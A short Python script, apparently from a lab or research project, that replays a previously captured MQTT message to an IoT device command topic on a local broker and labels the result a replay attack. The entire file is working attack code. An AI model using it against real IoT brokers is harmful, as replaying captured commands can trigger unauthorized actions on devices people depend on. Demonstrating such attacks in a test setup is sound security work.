from src.paths import ROOT

import paho.mqtt.client as mqtt

BROKER = "localhost"
PORT = 1883
TOPIC = "iot/device/command"

# Load the previously captured payload
with open(str(ROOT / "data/captured_message.json"), "r", encoding="utf-8") as file:
    captured_payload = file.read()

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect(BROKER, PORT, 60)
client.loop_start()

info = client.publish(
    TOPIC,
    captured_payload,
    qos=0,
    retain=False
)
info.wait_for_publish()

print("Replay attack message published:")
print(captured_payload)

client.disconnect()
client.loop_stop()
